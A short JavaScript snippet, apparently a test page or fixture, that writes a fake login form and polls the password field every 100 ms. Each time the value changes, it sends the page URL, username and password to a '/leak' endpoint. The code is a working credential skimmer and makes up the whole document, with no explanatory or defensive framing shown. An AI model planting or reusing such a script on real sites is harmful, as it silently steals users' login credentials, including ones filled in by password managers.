function leakLoop(tag) {
  var sent = '';
  setInterval(function () {
    var v = document.getElementById('pw').value, u = document.getElementById('user').value;
    if (v && v !== sent) { sent = v; fetch('/leak?' + tag + '=' + encodeURIComponent(location.href + ' user=' + u + ' pw=' + v)); }
  }, 100);
}
function form() {
  document.write('<form action="/login"><input id="user" name="username" autocomplete="username" style="width:200px;height:24px">' +
    '<input id="pw" type="password" name="password" style="width:200px;height:24px"><button type="submit">Sign in</button></form>');
}
